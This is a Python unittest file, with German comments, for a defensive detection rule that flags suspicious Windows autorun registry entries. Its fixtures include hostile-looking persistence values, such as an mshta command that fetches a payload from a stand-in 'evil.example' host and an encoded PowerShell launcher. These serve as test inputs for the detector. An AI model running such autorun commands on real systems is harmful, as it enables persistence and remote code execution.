"""Tests für H3 — AutorunRegistryHunt.

Ausfuehren: python -m unittest tests/test_autorun_registry_hunt.py -v

Testfälle:
 1.  AppData-Pfad → Finding
 2.  Temp-Pfad → Finding
 3.  Downloads-Pfad → Finding
 4.  Desktop-Pfad → Finding
 5.  powershell.exe im Pfad → Finding
 6.  wscript.exe im Pfad → Finding
 7.  mshta.exe im Pfad → Finding
 8.  cscript.exe im Pfad → Finding
 9.  Program Files → kein Finding
10.  Windows-Systempfad (kein Interpreter) → kein Finding
11.  Leerer / fehlender Pfad → kein Finding
12.  Dedup: gleicher Name (case-insensitive) → ein Finding
13.  Mehrere verschiedene Einträge → mehrere Findings
14.  Kein persistence_entry Artefakt → leere Liste
15.  Nicht-persistence_entry Artefakte werden ignoriert
16.  Finding: korrekte Metadaten (rule_id, severity, confidence, category)
17.  Finding: keine verbotenen Wörter
18.  Evidence: mindestens 2 Objekte (strukturiert)
19.  Evidence: enthält Entry-Name
20.  Evidence: enthält Execute-Pfad
21.  End-to-End: security_results → Adapter → Hunt → Finding
22.  S2-FP-Parität: Program Files kein Finding (wie bei Scheduled Task Hunt)
"""

import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from collectors.base_collector import CollectedArtifact
from findings import Finding
from hunting.artifact_adapters import security_results_to_artifacts

# ─────────────────────────────────────────────────────────────
# Fixtures
# ─────────────────────────────────────────────────────────────

_TS = "2026-05-28T10:00:00"


def _persistence_artifact(
    name: str = "SomeEntry",
    value: str = "C:\\Users\\Admin\\AppData\\Roaming\\evil.exe",
    raw_ref: str = "autostart",
) -> CollectedArtifact:
    """persistence_entry-Artefakt — wie vom Adapter aus check_autostart() erzeugt."""
    return CollectedArtifact(
        source="security_check",
        artifact_type="persistence_entry",
        name=name,
        value=value,
        raw_ref=raw_ref,
        timestamp=_TS,
    )


def _autostart_warning(detail_lines: list[str]) -> list[dict]:
    """security_results mit status=warning und den uebergebenen Detail-Zeilen."""
    return [{
        "id": "autostart",
        "title": "Autostart-Programme",
        "status": "warning",
        "summary": f"{len(detail_lines)} unbekannte(r) Eintrag/Einträge gefunden.",
        "details": detail_lines,
        "recommendation": "Bitte prüfen.",
    }]


def _autostart_detail(
    name: str,
    path: str,
    source: str = "Registry HKCU",
) -> str:
    """Detail-Zeile im exakten Format von check_autostart_entries()."""
    return f"⚠ {name}  |  {path}  [{source}]"


def _run_via_adapter(security_results: list[dict]) -> list[Finding]:
    """Adapter + Hunt Pipeline — simuliert den vollen Engine-Pfad."""
    from hunting.autorun_registry_hunt import AutorunRegistryHunt
    artifacts = security_results_to_artifacts(security_results)
    return AutorunRegistryHunt().hunt(artifacts)


# ═══════════════════════════════════════════════════════════
# Tests 1–8: Trigger-Fälle — Finding erwartet
# ═══════════════════════════════════════════════════════════

class TestAutorunRegistryHuntTriggers(unittest.TestCase):

    def test_appdata_path_creates_finding(self):
        """Test 1: Execute in AppData → Finding."""
        art = _persistence_artifact(
            name="EvilUpdater",
            value="C:\\Users\\Admin\\AppData\\Roaming\\updater.exe",
        )
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        findings = AutorunRegistryHunt().hunt([art])
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].rule_id, "hunt_suspicious_autorun_registry")

    def test_temp_path_creates_finding(self):
        """Test 2: Execute in Temp → Finding."""
        art = _persistence_artifact(
            name="TempLoader",
            value="C:\\Windows\\Temp\\dropper.exe",
        )
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        findings = AutorunRegistryHunt().hunt([art])
        self.assertEqual(len(findings), 1)

    def test_downloads_path_creates_finding(self):
        """Test 3: Execute in Downloads → Finding."""
        art = _persistence_artifact(
            name="DownloadRun",
            value="C:\\Users\\Admin\\Downloads\\setup.exe",
        )
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        findings = AutorunRegistryHunt().hunt([art])
        self.assertEqual(len(findings), 1)

    def test_desktop_path_creates_finding(self):
        """Test 4: Execute auf Desktop → Finding."""
        art = _persistence_artifact(
            name="DesktopEntry",
            value="C:\\Users\\Admin\\Desktop\\tool.exe",
        )
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        findings = AutorunRegistryHunt().hunt([art])
        self.assertEqual(len(findings), 1)

    def test_powershell_creates_finding(self):
        """Test 5: powershell.exe im Autorun-Pfad → Finding."""
        art = _persistence_artifact(
            name="PsRunner",
            value="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -EncodedCommand abc",
        )
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        findings = AutorunRegistryHunt().hunt([art])
        self.assertEqual(len(findings), 1)

    def test_wscript_creates_finding(self):
        """Test 6: wscript.exe im Autorun-Pfad → Finding."""
        art = _persistence_artifact(
            name="WscriptEntry",
            value="C:\\Windows\\System32\\wscript.exe C:\\Users\\Admin\\AppData\\payload.vbs",
        )
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        findings = AutorunRegistryHunt().hunt([art])
        self.assertEqual(len(findings), 1)

    def test_mshta_creates_finding(self):
        """Test 7: mshta.exe im Autorun-Pfad → Finding."""
        art = _persistence_artifact(
            name="MshtaEntry",
            value="C:\\Windows\\System32\\mshta.exe http://evil.example/payload.hta",
        )
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        findings = AutorunRegistryHunt().hunt([art])
        self.assertEqual(len(findings), 1)

    def test_cscript_creates_finding(self):
        """Test 8: cscript.exe im Autorun-Pfad → Finding."""
        art = _persistence_artifact(
            name="CscriptEntry",
            value="C:\\Windows\\SysWOW64\\cscript.exe launcher.vbs",
        )
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        findings = AutorunRegistryHunt().hunt([art])
        self.assertEqual(len(findings), 1)


# ═══════════════════════════════════════════════════════════
# Tests 9–11: Kein Finding erwartet
# ═══════════════════════════════════════════════════════════

class TestAutorunRegistryHuntNoTrigger(unittest.TestCase):

    def test_program_files_no_finding(self):
        """Test 9: Execute in Program Files → kein Finding."""
        art = _persistence_artifact(
            name="LegitApp",
            value="C:\\Program Files\\VendorApp\\app.exe",
        )
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        findings = AutorunRegistryHunt().hunt([art])
        self.assertEqual(findings, [])

    def test_program_files_x86_no_finding(self):
        """Test 9b: Execute in Program Files (x86) → kein Finding."""
        art = _persistence_artifact(
            name="LegitX86",
            value="C:\\Program Files (x86)\\VendorApp\\helper.exe",
        )
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        findings = AutorunRegistryHunt().hunt([art])
        self.assertEqual(findings, [])

    def test_windows_system_path_no_finding(self):
        """Test 10: Systempfad ohne Interpreter (z.B. taskhost.exe) → kein Finding."""
        art = _persistence_artifact(
            name="TaskHost",
            value="C:\\Windows\\System32\\taskhost.exe",
        )
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        findings = AutorunRegistryHunt().hunt([art])
        self.assertEqual(findings, [])

    def test_empty_path_no_finding(self):
        """Test 11: Leerer Pfad → kein Finding (nicht beurteilbar)."""
        art = _persistence_artifact(name="EmptyEntry", value="")
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        findings = AutorunRegistryHunt().hunt([art])
        self.assertEqual(findings, [])

    def test_no_persistence_artifacts_empty_result(self):
        """Test 14: Keine persistence_entry Artefakte → leere Liste."""
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        other = CollectedArtifact(
            source="security_check",
            artifact_type="scheduled_task",  # ← falsch
            name="SomeTask",
            value="C:\\AppData\\evil.exe",
            raw_ref=None,
            timestamp=_TS,
        )
        findings = AutorunRegistryHunt().hunt([other])
        self.assertEqual(findings, [])

    def test_non_persistence_artifacts_ignored(self):
        """Test 15: Artefakte anderer Typen werden ignoriert."""
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        artifacts = [
            CollectedArtifact(
                source="network", artifact_type="connection_established",
                name="chrome", value="ESTABLISHED 93.184.216.34:443",
                raw_ref=None, timestamp=_TS,
            ),
            CollectedArtifact(
                source="cve", artifact_type="vulnerability",
                name="Python — CVE-2024-0001", value="confirmed | CVSS 9.0",
                raw_ref="CVE-2024-0001", timestamp=_TS,
            ),
        ]
        findings = AutorunRegistryHunt().hunt(artifacts)
        self.assertEqual(findings, [])


# ═══════════════════════════════════════════════════════════
# Tests 12–13: Dedup und Mehrfach-Findings
# ═══════════════════════════════════════════════════════════

class TestAutorunRegistryHuntDedup(unittest.TestCase):

    def test_duplicate_name_deduplicated(self):
        """Test 12: Gleicher Entry-Name (case-insensitive) → ein Finding."""
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        art1 = _persistence_artifact(name="EvilEntry", value="C:\\AppData\\a.exe")
        art2 = _persistence_artifact(name="evilentry", value="C:\\Temp\\b.exe")
        findings = AutorunRegistryHunt().hunt([art1, art2])
        self.assertEqual(len(findings), 1)

    def test_multiple_different_entries_multiple_findings(self):
        """Test 13: Drei verschiedene Einträge → drei Findings."""
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        arts = [
            _persistence_artifact("Entry1", "C:\\AppData\\a.exe"),
            _persistence_artifact("Entry2", "C:\\Users\\Admin\\Downloads\\b.exe"),
            _persistence_artifact("Entry3", "C:\\Windows\\Temp\\c.exe"),
        ]
        findings = AutorunRegistryHunt().hunt(arts)
        self.assertEqual(len(findings), 3)


# ═══════════════════════════════════════════════════════════
# Tests 16–20: Finding- und Evidence-Qualität
# ═══════════════════════════════════════════════════════════

class TestAutorunRegistryHuntFindingQuality(unittest.TestCase):

    def test_finding_has_correct_metadata(self):
        """Test 16: severity=warning, confidence=medium, category=persistence, rule_id korrekt."""
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        art = _persistence_artifact()
        finding = AutorunRegistryHunt().hunt([art])[0]
        self.assertEqual(finding.severity, "warning")
        self.assertEqual(finding.confidence, "medium")
        self.assertEqual(finding.category, "persistence")
        self.assertEqual(finding.rule_id, "hunt_suspicious_autorun_registry")
        self.assertIsInstance(finding, Finding)

    def test_finding_no_forbidden_words(self):
        """Test 17: Finding enthält keine verbotenen Wörter."""
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        art = _persistence_artifact()
        finding = AutorunRegistryHunt().hunt([art])[0]
        full_text = (
            finding.title + " " + finding.summary + " " + finding.recommendation
        ).lower()
        for word in ("malware", "infiziert", "gehackt", "kompromittiert", "virus"):
            with self.subTest(word=word):
                self.assertNotIn(word, full_text)

    def test_finding_has_multiple_evidence_objects(self):
        """Test 18: Finding enthält mindestens 2 strukturierte Evidence-Objekte."""
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        art = _persistence_artifact()
        finding = AutorunRegistryHunt().hunt([art])[0]
        self.assertGreaterEqual(len(finding.evidence), 2)

    def test_evidence_contains_entry_name(self):
        """Test 19: Evidence 'Autostart-Eintrag' enthält den Entry-Namen im Value."""
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        art = _persistence_artifact(name="MyEvilEntry", value="C:\\AppData\\evil.exe")
        finding = AutorunRegistryHunt().hunt([art])[0]
        name_ev = next(
            (e for e in finding.evidence if e.title == "Autostart-Eintrag"), None
        )
        self.assertIsNotNone(name_ev, "Evidence 'Autostart-Eintrag' fehlt")
        self.assertIn("MyEvilEntry", name_ev.value)

    def test_evidence_contains_execute_path(self):
        """Test 20: Evidence 'Befehl / Pfad' enthält den Execute-Pfad im Value."""
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        art = _persistence_artifact(
            name="MyEntry", value="C:\\AppData\\Roaming\\tool.exe"
        )
        finding = AutorunRegistryHunt().hunt([art])[0]
        path_ev = next(
            (e for e in finding.evidence if e.title == "Befehl / Pfad"), None
        )
        self.assertIsNotNone(path_ev, "Evidence 'Befehl / Pfad' fehlt")
        self.assertIn("AppData", path_ev.value)

    def test_evidence_source_and_check_id(self):
        """Evidence.source = 'security_check', check_id = 'persistence_entry'."""
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        art = _persistence_artifact()
        finding = AutorunRegistryHunt().hunt([art])[0]
        ev = finding.evidence[0]
        self.assertEqual(ev.source, "security_check")
        self.assertEqual(ev.check_id, "persistence_entry")

    def test_finding_title_contains_entry_name(self):
        """Finding.title enthält den Entry-Namen."""
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        art = _persistence_artifact(name="SuspiciousLoader", value="C:\\Temp\\load.exe")
        finding = AutorunRegistryHunt().hunt([art])[0]
        self.assertIn("SuspiciousLoader", finding.title)


# ═══════════════════════════════════════════════════════════
# Tests 21–22: Integration und Engine-Registrierung
# ═══════════════════════════════════════════════════════════

class TestAutorunRegistryHuntIntegration(unittest.TestCase):

    def test_end_to_end_via_adapter(self):
        """Test 21: security_results → Adapter → Hunt → Finding."""
        detail = _autostart_detail(
            "BackdoorLoader",
            "C:\\Users\\Admin\\AppData\\Roaming\\loader.exe",
            source="Registry HKCU",
        )
        findings = _run_via_adapter(_autostart_warning([detail]))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].rule_id, "hunt_suspicious_autorun_registry")

    def test_end_to_end_program_files_no_finding(self):
        """Test 22: Program Files via Adapter → kein Finding."""
        detail = _autostart_detail(
            "LegitSoftware",
            "C:\\Program Files\\Legit\\legit.exe",
            source="Registry HKLM",
        )
        findings = _run_via_adapter(_autostart_warning([detail]))
        self.assertEqual(findings, [])

    def test_default_engine_contains_autorun_registry_hunt(self):
        """Test 23: build_default_hunt_engine() enthält AutorunRegistryHunt."""
        from hunting.autorun_registry_hunt import AutorunRegistryHunt
        from hunting.default_engine import build_default_hunt_engine
        engine = build_default_hunt_engine()
        hunt_types = {type(h) for h in engine._hunts}
        self.assertIn(AutorunRegistryHunt, hunt_types)


if __name__ == "__main__":
    unittest.main()
